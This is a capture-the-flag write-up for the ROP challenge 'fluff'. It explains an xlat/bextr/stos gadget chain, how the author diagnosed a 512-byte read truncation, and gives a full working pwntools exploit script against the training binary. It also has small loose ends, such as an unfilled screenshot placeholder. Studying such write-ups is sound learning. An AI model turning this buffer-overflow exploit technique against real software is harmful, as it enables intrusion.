# `fluff` — ROP Exploit Writeup

## Challenge Summary

We have a buffer overflow. We need to call `print_file` with a pointer to the path `"flag.txt"`, but unlike the previous challenge, we don't have a `mov [reg], reg` gadget.

The hint was clear: we needed to find a way to write `"flag.txt"` into `.bss` using the available gadgets. Looking into `objdump`, I found a weird asm instruction:

```
0000000000400628 <questionableGadgets>:
  400628: d7                    xlat   BYTE PTR [rbx]
  400629: c3                    ret
  40062a: 5a                    pop    rdx
  40062b: 59                    pop    rcx
  40062c: 48 81 c1 f2 3e 00 00  add    rcx,0x3ef2
  400633: c4 e2 e8 f7 d9        bextr  rbx,rcx,rdx
  400638: c3                    ret
  400639: aa                    stos   BYTE PTR [rdi],al
  40063a: c3                    ret
```

---

## Step 1 — Understanding the Three Gadgets

### 1. `BEXTR` gadget — build an arbitrary address in RBX

```asm
pop rdx
pop rcx
add rcx, 0x3ef2
bextr rbx, rcx, rdx
ret
```

In simple words, `bextr` is equivalent to this:

```
rbx = (rcx >> start) & ((1 << len) - 1)
```

where `start` is bits `[7:0]` of `rdx`, and `len` is bits `[15:8]`.

So to make `rbx = rcx`, we need `start = 0` and `len = 64`, meaning `rdx = 0x4000`.

**Net effect:** lets us load an arbitrary 64-bit address into `RBX`.

### 2. `XLAT` gadget — read one byte from memory into AL

```asm
xlat BYTE PTR [rbx]
ret
```

`xlat` is an old x86 instruction: `AL = mem[RBX + AL]`.

This instruction is rare to find in a binary. It dereferences `RBX + AL` into `AL`, so it's clear this would compound the value of `AL` on each subsequent call. It would be better to set `AL` to `0` beforehand, so I looked for a gadget to zero `RAX`.

### Bonus gadget — `ZERO`

```asm
mov eax, 0
pop rbp
ret
```

Ironically, this is the tail end of the `main` function.

**Net effect:** `AL` = the character we want to write, sourced from wherever that byte value already exists in memory.

### 3. `STOS` gadget — write AL to memory and auto-advance

```asm
stos BYTE PTR [rdi], al
ret
```

`stos` writes `AL` to `mem[RDI]`, then increments `RDI` by 1 if `DF = 0` (and decrements it if `DF = 1`). So it behaves like: `mem[rdi] = al ; rdi++ ; ret`.

We only need to set `RDI = bss_address` **once**, before the whole loop starts. After that, every `STOS` call in the chain writes the next byte and moves `RDI` forward on its own — we don't need to re-`pop rdi` between characters.

**Net effect:** writes one byte to our target scratch buffer (`.bss + offset`) and advances the write pointer automatically.

### Putting it together — the write primitive

For every character `c` in `"flag.txt"`:

1. `BEXTR` → point `RBX` at some address in the binary where the byte value `c` already exists.
2. Reset `AL` to `0` (see the `ZERO` gadget above) so `xlat`'s `RBX + AL` addition doesn't drift.
3. `XLAT` → `AL = c`.
4. `STOS` → write `c` to `[RDI]`, then `RDI++`.

Repeated 8 times (once per character of `"flag.txt"`), this reconstructs the string byte-by-byte at a chosen `.bss` address, entirely without any "write-what-where" gadget in the traditional sense.

---

## Step 2 — First Attempt: Why It Didn't Work

The first version of the exploit built one long chain: 40 bytes of padding, a `pop rdi ; bss` setup, then **9 gadget addresses per character** (`BEXTR, ctrl, addr, ZERO, 0, XLAT, POP_RDI, loc, STOS`) for all 8 characters of `flag.txt`, followed by the final call to `print_file`.

First, I diagnosed the stack mapping:

![](assets/05.png)

Sending this and inspecting the stack in GDB with:

```
pwndbg> x/100xg $rsp
```

![this is the payload on the stack](assets/01.png)
![notice the cutoff at 0x7ffcb77a3c60](assets/02.png)

This showed something suspicious: the chain looked perfect for the first **6** characters (`f`, `l`, `a`, `g`, `.`, `t`), then **cut off mid-gadget** partway through the 7th character (`x`), and the final `print_file` call never appeared on the stack at all. Past that point, the memory dump showed unrelated leftover pointer values (old `argv`/`envp`-style addresses), confirming this wasn't a crash — it was **truncation**: the rest of the payload simply never got written into memory.

### Diagnosing it

```
pwndbg> disass pwnme
```

![](assets/03.png)

This showed the input-reading call had a fixed size cap. Counting exactly how many bytes made it onto the stack before the cutoff:

```
padding:               40 bytes
6 complete iterations:  6 x 72 bytes = 432 bytes
1 partial iteration:    40 bytes
                        -----
total:                  512 bytes = 0x200
```

**Exactly 512 bytes** — which matched the size argument passed to the `read`/input function in `pwnme`.

### Confirming it in GDB (screenshots)

*[Insert your screenshots here — e.g. the `x/100xg $rsp` dump showing the cutoff at the 7th character, and the `disass pwnme` output showing the `0x200` (512) size argument to the read call.]*

---

## Step 3 — Fixing It: Shrinking the Chain

Each per-character write originally cost **9 qwords (72 bytes)**: `BEXTR, ctrl, addr, ZERO, 0, XLAT, STOS`.

So instead of zeroing `AL`, I need to subtract the last value of `AL` from `RBX`. After debugging, I found that right before `xlat`, `AL = 0xb` — very clean.

![](assets/06.png)

Removing `ZERO, 0` would be the solution.

---

## Step 4 — Final Working Exploit
looking for pointers into "flag.txt" 
I set a setup function for this purpose 

```
f -> 0x4003c4
l -> 0x400239
a -> 0x4003d6
g -> 0x4003cf
. -> 0x40024e
t -> 0x400192
x -> 0x400246
t -> 0x400192
```

```python
from pwn import *

binary = './fluff'
elf = context.binary = ELF(binary)
context.log_level = "debug"
context.terminal = ['tmux', 'splitw', '-h']

### gadgets
"""
0000000000400628 <questionableGadgets>:
  400628: d7                    xlat   BYTE PTR [rbx]
  400629: c3                    ret
  40062a: 5a                    pop    rdx
  40062b: 59                    pop    rcx
  40062c: 48 81 c1 f2 3e 00 00  add    rcx,0x3ef2
  400633: c4 e2 e8 f7 d9        bextr  rbx,rcx,rdx
  400638: c3                    ret
  400639: aa                    stos   BYTE PTR [rdi],al
  40063a: c3                    ret
  40063b: 0f 1f 44 00 00        nop    DWORD PTR [rax+rax*1+0x0]
"""

POP_RDI = 0x4006a3   # pop rdi ; ret
RET     = 0x400295   # ret
STOS    = 0x400639   # stos BYTE PTR [rdi], al ; ret  <=> mem[RDI]=AL ; RDI++
XLAT    = 0x400628   # AL = mem[RBX + AL]
BEXTR   = 0x40062a    # pop rdx ; pop rcx ; add rcx,0x3ef2 ; bextr rbx,rcx,rdx ; ret
ZERO    = 0x400610    # mov eax,0 ; pop rbp ; ret  (resets AL to 0)
OFFSET  = 40

flag = b"flag.txt"
bss = elf.bss() + 0x100


def setup(flag):
    flagadd = []
    for c in flag:
        try:
            addr = next(elf.search(bytes([c])))
            flagadd.append(addr)
            print(f"{chr(c)} -> {hex(addr)}")
        except StopIteration:
            print(f"{chr(c)} not found")
    return flagadd


def write_byte(flagadd):
    payload = b""
    for i in range(len(flagadd)):
        if i == 0:
            subal = 0xb
        else:
            subal = flag[i - 1]
        # goal: RBX = address("f")
        # xlat does: AL = mem[RBX + AL]
        # bextr does: RBX = RCX = (popped_value + 0x3ef2)
        # so popped_value = target_addr - 0x3ef2 - (current AL leftover)
        addr = flagadd[i] - 0x3ef2 - subal
        pay = flat(
            BEXTR,
            0x4000,   # start=0, len=64 -> RBX = RCX unchanged
            addr,
            XLAT,     # AL = target character
            STOS      # mem[RDI]=AL ; RDI++
        )
        payload += pay
    return payload


flagadd = setup(flag)

payload = flat(b"A" * OFFSET, POP_RDI, bss)
payload += write_byte(flagadd)
payload += p64(RET)
payload += p64(POP_RDI)
payload += p64(bss)
payload += p64(elf.plt['print_file'])

# for debugging the payload:
# p = gdb.debug('./fluff', '''
#                b pwnme
#                c
#                ''')

p = process()
p.recvuntil(b"> ")
p.sendline(payload)
p.interactive()
```

![flag](assets/04.png)

### Why this version works

- **Fits under the 512-byte read cap.**
- **`RDI` is set once**, and `STOS`'s auto-increment behavior does the rest — no wasted gadgets re-pointing it every loop iteration.
- **`AL` tracking via `subal`** avoids needing the separate `ZERO` gadget.

---

## Step 5 — Debugging Workflow Used

1. **Verified the offset to the saved return address** using a `cyclic` pattern and checking the crash address in GDB, confirming `OFFSET = 40` was correct before trusting anything downstream.
2. **Ran the exploit under `gdb.debug()`**, breaking at `pwnme`, to inspect the stack live instead of guessing:
   ```python
   p = gdb.debug('./fluff', gdbscript='''
   b pwnme
   c
   ''')
   ```
3. **Dumped the stack** after sending the payload with:
   ```
   pwndbg> x/100xg $rsp
   ```
   and manually counted qwords against the expected gadget chain layout to spot exactly where it diverged from what was intended.
4. **Checked the mapped stack region** with `vmmap` to rule out "running out of stack space" as an explanation — confirmed there was ~11 KB of headroom above the payload, meaning space wasn't the constraint, which pointed attention back toward the input function's read-size cap instead.
5. **Disassembled `pwnme`** to find the actual size argument passed to the read call, confirming the 512-byte cap that explained the truncation.
6. **Recomputed exact payload size** in Python (`len(payload)`) and compared it directly against the 512-byte limit to validate the fix before re-running.
7. **Verified `AL`'s value** at the start of the ROP chain in GDB (`p/x $al` at the first `XLAT` breakpoint) before trusting the `subal` optimization that removed the `ZERO` gadget.